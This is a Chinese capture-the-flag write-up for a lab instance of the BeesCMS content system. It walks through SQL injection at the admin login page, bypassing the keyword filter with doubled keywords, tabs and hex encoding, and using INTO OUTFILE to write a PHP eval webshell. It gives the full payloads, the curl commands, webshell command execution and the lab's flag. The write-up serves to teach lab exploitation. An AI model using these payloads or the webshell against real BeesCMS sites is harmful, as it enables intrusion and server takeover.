---
title: "【web】墨者学院-BeesCMS"
date: 2026-12-11 12:11:00
tags:
  - CTF
  - web
  - BeesCMS
  - SQL注入
categories: CTF
---


# 墨者 BeesCMS（登录处 SQL 注入 Getshell）解题 WP

- 靶场地址：`http://119.3.165.128:40046`
- 指纹：`BEESCMS`、`nginx`、`PHP/5.6.39`、`MariaDB`
- 考点：后台登录处 SQL 注入、关键字过滤绕过、`INTO OUTFILE` 写 shell
- 结果：一句话落盘 `/var/www/html/upload/`，读取根目录 `/key.txt`



## 一、思路总览

1. 后台图片上传、模板管理都因为 `iconv()` 缺失直接 fatal，走不通
2. 附件上传有扩展名白名单，也走不通
3. 回到登录处 `/admin/login.php`，用户名存在 SQL 注入
4. 报错会把“过滤后的 SQL”打出来，等于拿到过滤器说明书
5. 用双写、制表符、hex 编码绕过，`INTO OUTFILE` 写一句话
6. 连接一句话，读 `/key.txt`


## 二、复现步骤

### 2.1 环境与入口

- 前台：`http://119.3.165.128:40046/`
- 后台：`http://119.3.165.128:40046/admin/login.php`
- 登录页有验证码，字段为 `user`、`password`、`code`、`submit`

### 2.2 先排掉走不通的路

登录进后台（弱口令 `admin/admin`）后实测：

| 功能 | 结果 |
|---|---|
| 图片上传 | `Fatal error: Call to undefined function iconv() in /var/www/html/includes/fun.php` |
| 模板页管理 | 同样 `iconv()` fatal |
| 附件上传 | 扩展名白名单 `zip\|gz\|rar\|iso\|doc\|xsl\|ppt\|wps\|swf\|...`，`.php` 被拒 |

所以不要在后台绕，回到登录处打 SQL 注入。

### 2.3 注入点确认

⚠️ 先注意：**用户名输入框只填 `admin'`（一个英文半角单引号），不要带 `user=` 前缀，也不要把下面回显的整段 SQL 复制进去。**

用 Burp / curl 发请求时，表单体是：

```text
user=admin'&password=x&code=<验证码>&submit=true
```

提交后，服务器会回显下面这段**完整的 SQL（这是回显，不是输入）**：

```sql
select id,admin_name,admin_password,admin_purview,is_disable
from bees_admin where admin_name='admin'' limit 0,1
```

看到 `admin''`（两个连续单引号）就说明打中注入点了。由此得到：

- 表名 `bees_admin`
- 5 个字段：`id,admin_name,admin_password,admin_purview,is_disable`
- 查询末尾拼了 `limit 0,1`
- 密码是 md5 无盐（后面写 shell 时也会带出来：`21232f...` 就是 `md5("admin")`）

### 2.4 把报错当“过滤器说明书”

这题不用猜过滤器，报错里的 `sql:` 行就是过滤后的语句，拿探针一测就知道规则。

| 探针输入 | 回显里的 SQL 片段 | 结论 |
|---|---|---|
| `admin' uniunionon seselectlect 1,2,3,4,5#` | `admin' uniunionon select ...` | `select` 是子串删除一次 |
| `admin' union seselectlect ...` | `admin'select ...` | 带空格的 ` union ` 被删 |
| `... uniony seselectlectz inintow outoutfilefilev ...` | `... uniony selectz inintow outfilev ...` | `select`/`outfile` 子串删；`union`、`into` 只有带空格才删 |
| `...5 in into outoutfilefile...` | `...5into outfile...` | ` in ` 被删，把 `into` 前的空格吃掉了 |

### 2.5 绕过对照表

| 关键字 | 过滤表现 | 绕过写法 | 过滤后 |
|---|---|---|---|
| `select` | 子串删除一次 | `seselectlect` | `select` |
| `outfile` | 子串删除一次 | `outoutfilefile` | `outfile` |
| `union` | 只删带空格的 ` union ` | `uni union on` | `union` |
| `into` | 只删带空格的 ` into ` | 用制表符 `%09into%09` | `into` |
| ` in ` | 连空格一起删 | 不用空格包 `in` | — |
| `/**/` | `*` 被删，变成 `/` | 不要用 | — |
| PHP 的 `< > "` | `htmlspecialchars` 转义 | 整段 PHP 用 hex | 还原 |

### 2.6 写一句话

PHP 原文：

```php
<?php echo "OK123"; @eval($_POST[cmd]); ?>
```

Hex 编码：

```text
3c3f706870206563686f20224f4b313233223b20406576616c28245f504f53545b636d645d293b203f3e
```

完整 payload（`%09` 是 Tab，`%23` 是 `#` 注释）：

```text
user=admin' uni union on seselectlect 1,2,3,4,0x3c3f706870206563686f20224f4b313233223b20406576616c28245f504f53545b636d645d293b203f3e%09into%09outoutfilefile%09'/var/www/html/upload/bx9.php'%23&password=x&code=<验证码>&submit=true
```

⚠️ **这条 payload 必须整条复制，只能用 Burp 或 curl 发**：`%09`/`%23` 是 URL 编码，贴进浏览器输入框会被还原成普通字符，`&`、`=` 还会被当成表单分隔符吃掉，直接就废了。

用 curl 复现（把 PHPSESSID 和验证码换成自己的）：

```bash
curl -s -b "PHPSESSID=<你的会话>" -H "Content-Type: application/x-www-form-urlencoded" --data-raw "user=admin' uni union on seselectlect 1,2,3,4,0x3c3f706870206563686f20224f4b313233223b20406576616c28245f504f53545b636d645d293b203f3e%09into%09outoutfilefile%09'/var/www/html/upload/bx9.php'%23&password=x&code=<验证码>&submit=true" "http://119.3.165.128:40046/admin/login.php?action=ck_login"
```

**成功标志**（满足任意一条即成功）：

- 返回“不存在该管理用户”（正常写入）
- 或返回 `操作数据库失败 File '/var/www/html/upload/bx9.php' already exists`（文件已经写入过，SQL 已通过语法检查并执行，只是不覆盖同名文件）

### 2.7 验证一句话

```bash
curl http://119.3.165.128:40046/upload/bx9.php
```

实测输出：

```text
9	admin	21232f297a57a5a743894a0e4a801fc3	1	0
1	2	3	4	OK123
```

第一行是原查询带出来的 admin 行（`21232f...` 就是 `md5("admin")`），第二行是 union 进去的 PHP，`OK123` 正常执行——getshell 完成。

### 2.8 读 key

```bash
curl -X POST --data-urlencode "cmd=system('ls -la /');" http://119.3.165.128:40046/upload/bx9.php
# 根目录看到 /key.txt

curl -X POST --data-urlencode "cmd=system('cat /key.txt');" http://119.3.165.128:40046/upload/bx9.php
```

实测输出（`OK123` 后面直接跟 key）：

```text
9	admin	21232f297a57a5a743894a0e4a801fc3	1	0
1	2	3	4	OK123mozhe237b63355122d3581e3893c81c0
```

---

## 三、小知识点

### 3.1 单引号为什么能注入

`htmlspecialchars()` 默认只转义 `& < > "`，**不转义单引号**。代码如果只用默认参数处理用户名，单引号就能闭合 SQL 字符串。

打引号时要看清是哪一种：

| 字符 | 名称 | 能否闭合 SQL 字符串 |
|---|---|---|
| `'` | 英文半角单引号 U+0027 | 能，只能用这个 |
| `"` | 英文双引号 U+0022 | 默认只是普通字符 |
| `‘ ’ “ ”` | 中文全角引号 | 不行，会被当字符串内容 |

中文输入法敲 `'` 很容易变成 `‘`，建议切英文输入法，或在记事本敲好确认是半角再粘贴。

### 3.2 报错回显的价值

很多 CMS 出错时会把完整 SQL 打出来，这一行信息量很大：

- 表名、字段名、字段数
- 过滤后的关键字长什么样
- 末尾拼接了什么（比如 `limit 0,1`）

这题就是靠报错把过滤器规则一条条试出来的。

### 3.3 双写绕过原理

过滤器如果只做一次 `str_replace('select','',$str)`，那么：

```text
seselectlect  →  se + lect  →  select
outoutfilefile →  out + file →  outfile
```

如果过滤器循环删除直到没有关键字，双写就无效了，需要换编码/注释/换行等手法。

### 3.4 空格与关键字绕过

| 手法 | 说明 |
|---|---|
| 制表符 `%09` | MySQL 当空白，过滤器的 ` union ` 匹配不到 |
| 换行 `%0a` | 同上 |
| 内联注释 `/**/` | 本题 `*` 被删，不可用 |
| 括号 | `select(1)` 之类 |
| 大小写 | 看过滤器是否大小写敏感 |

### 3.5 hex 编码写 PHP

`htmlspecialchars` 会把 `<` `>` `"` 转义，直接写 `<?php ... ?>` 会变成 `&lt;?php ... ?&gt;`。

把整段 PHP 转成 `0x...` 再交给 MySQL，数据库落盘时还原成原始字符，既躲过转义，也躲过关键字检查。

### 3.6 INTO OUTFILE 的条件

- MySQL 用户有 `FILE` 权限
- `secure_file_priv` 允许该目录
- 目标目录对 MySQL 进程可写
- 目标文件不存在（存在会报 `already exists`，不会覆盖）

本题能写进 `/var/www/html/upload/`，说明这几个条件都满足。

### 3.7 为什么文件里有两行

`SELECT ... INTO OUTFILE` 写的是**整个结果集**。

我们的语句是：

```sql
select ... where admin_name='admin'
union select 1,2,3,4,0x...
into outfile '/var/www/html/upload/bx9.php'
```

前半段命中了 admin 行，所以文件里先写了 admin 行，再写 union 行。副作用是把 admin 的 md5 密码也带出来了。

### 3.8 验证码复用

这个登录页的验证码验证过一次后，同一会话内不刷新可以反复提交，等于可以拿一个验证码暴力枚举/反复注入。这是“验证码设计缺陷”。

### 3.9 md5 无盐

`admin` 的 md5 是 `21232f297a57a5a743894a0e4a801fc3`，在线彩虹表一查就出。密码存储应该用 `password_hash()` 这类带盐慢哈希。

### 3.10 URL 编码在注入里的作用

`%09`（Tab）、`%23`（`#`）、`%0a`（换行）这类 URL 编码只在**服务端解析请求时**还原。所以：

- 用 Burp/curl 发 `--data-raw`/Body 时，`%09` 能原样到达后台再被还原 → 起到绕过作用
- 把整条 payload 贴进浏览器输入框，浏览器只会对普通字符自动编码，你写死的 `%09` 会被当字面量或被二次处理 → 绕过失效



## 四、踩坑记录

1. **iconv 缺失**：图片上传和模板管理都因为 `Call to undefined function iconv()` 直接 fatal，别在这两个功能上耗时。
2. **引号敲错**：输成 `admin"`（双引号）或 `admin‘`（中文引号），回显会变成 `admin_name='admin"`，看起来“对不上”。必须是英文半角单引号。
3. **别把回显的 SQL 当 payload**：用户名输入框只填 `admin'`。把整段 SQL 粘进去，过滤器会删掉 `select/from/where` 和空格，回显变成 `admin_name=' id,admin_name,admin_password,...'` 一坨对不上的东西。
4. **payload 不能贴浏览器输入框**：把 `user=...&password=...` 整条贴进用户名框，`&`、`=` 会被吃掉（回显看到 `code51f7&submittrue`），`%09` 变成字面量，必然失败。只能 Burp/curl。
5. **hex 不能手抄**：42 字节的十六进制手敲必错，实测抄错后 PHP 变成乱码 (`echo"$??#2#?..."`)。直接复制正确串，或自己用脚本转。
6. **`/**/` 不可用**：过滤器会删 `*`，`/**/` 变成 `/`，SQL 直接语法错误。
7. **`" in into "` 空格吞噬**：` in ` 被删会把 `into` 前的空格吃掉，最后变成 `5into`，需要改用制表符。
8. **文件已存在**：`INTO OUTFILE` 不会覆盖同名文件，报 `already exists` 也是注入成功的表现（说明 SQL 已执行到落盘这步），换文件名或直接验证已有文件。
9. **后台会话**：某些请求会 `Set-Cookie` 换新的 `PHPSESSID`，脚本里要从会话对象取最新 cookie，手拼旧值会失效。
10. **验证码**：注入不需要登录，只需要一个验证码通过一次，后续同一会话可复用。



## 五、答案

```text
KEY: mozhe237b63355122d3581e3893c81c0
```

